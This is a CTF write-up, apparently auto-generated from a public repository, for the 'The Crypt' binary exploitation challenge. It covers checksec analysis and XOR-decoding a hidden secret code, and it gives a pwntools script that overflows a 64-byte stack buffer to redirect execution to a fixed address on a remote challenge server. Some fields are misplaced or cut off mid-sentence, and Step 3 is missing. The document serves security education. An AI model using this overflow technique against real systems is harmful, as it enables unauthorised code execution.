# The Crypt

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F01E4C1AC0AF9AB8`
> Repository: Gems52/deadface-ctf-2026-writeups
> Original path: writeups/pwn/the-crypt.md
> Source: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/pwn/the-crypt.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** is this binary for, and what security protections does it have enabled? The answer directly shapes the exploitation strategy.
**Difficulty:** 

## Description

An incident-response team found a mysterious program on several compromised machines. Running it shows a spooky "crypt" themed terminal game that asks for a secret code. The binary and a remote server address are given to attack once the mechanics are understood.

## Concept

Reproduce the documented solution for The Crypt and recover the flag.

## Objective

Reproduce the documented solution for The Crypt and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/3 snippets parsed; none executed.

## Indicators

- Step 1: First look at the binary
- Step 2: Find the "secret code" check
- Step 4: Build and run the exploit with pwntools
- Flag

## Tools

python, pwntools, checksec, file

## Phases

### analysis: Step 1: First look at the binary

Before writing a single line of exploit code: what platform is this binary for, and what security protections does it have enabled? The answer directly shapes the exploitation strategy. Two details stand out immediately: "No canary found" means the stack has no protection against classic buffer overflows, and "No PIE" means every function in the program always loads at the exact same memory address, no address leak needed, addresses can be hard-coded.

```bash
file The_Crypt
The_Crypt: ELF 64-bit LSB executable, x86-64, ... not stripped

checksec --file=The_Crypt
RELRO: Partial RELRO
Stack: No canary found
NX:    NX enabled
PIE:   No PIE (0x400000)
```

### analysis: Step 2: Find the "secret code" check

Listing the program's own functions with nm and reading the disassembly of de_crypt() revealed something surprising: this function completely ignores whatever the player types. Instead, it copies a hidden global byte array, XOR-ing every byte with the constant 0x13, into the comparison buffer. The "password check" is really just unlocking a fixed string that was always baked into the binary. The decoded secret code is literally <REDACTED_VALUE>, and sure enough, the disassembly also cont

```python
s = "\\cv}LG{vLW||aLG|L]|d{vav"
print(bytes(b ^ 0x13 for b in s.encode()))
```

**Expected:** b'<REDACTED_VALUE>'

### exploitation: Step 4: Build and run the exploit with pwntools

This exact payload was first tested against a local copy of the binary to confirm the offset was correct (it tried to open a local flag.txt and failed safely, proving the redirection worked) before running it against the real remote server, which held the actual flag file.

```python
from pwn import *
context.arch = 'amd64'
r = remote('{target_ip}', 5001)

secret = b"<REDACTED_VALUE>"
r.sendlineafter(b"Required): ", secret)

offset = 0x40 + 8            # 64-byte buffer + saved rbp
nowhere_addr = 0x401660
payload = b"A" * offset + p64(nowhere_addr)
r.sendline(payload)
r.interactive()
```

### flag_recovery: Flag

Lesson: a missing stack canary plus a known, fixed memory layout (no PIE) is enough to hijack a program's execution flow with nothing more than carefully counted bytes. ← Back to index

Documented artifact:

## Source

- Repository: `Gems52/deadface-ctf-2026-writeups`
- Path: `writeups/pwn/the-crypt.md`
- Commit: `ea9f891a7b86244656e60ddbad81cf3c8d8fe231`
- URL: https://github.com/Gems52/deadface-ctf-2026-writeups/blob/ea9f891a7b86244656e60ddbad81cf3c8d8fe231/writeups/pwn/the-crypt.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
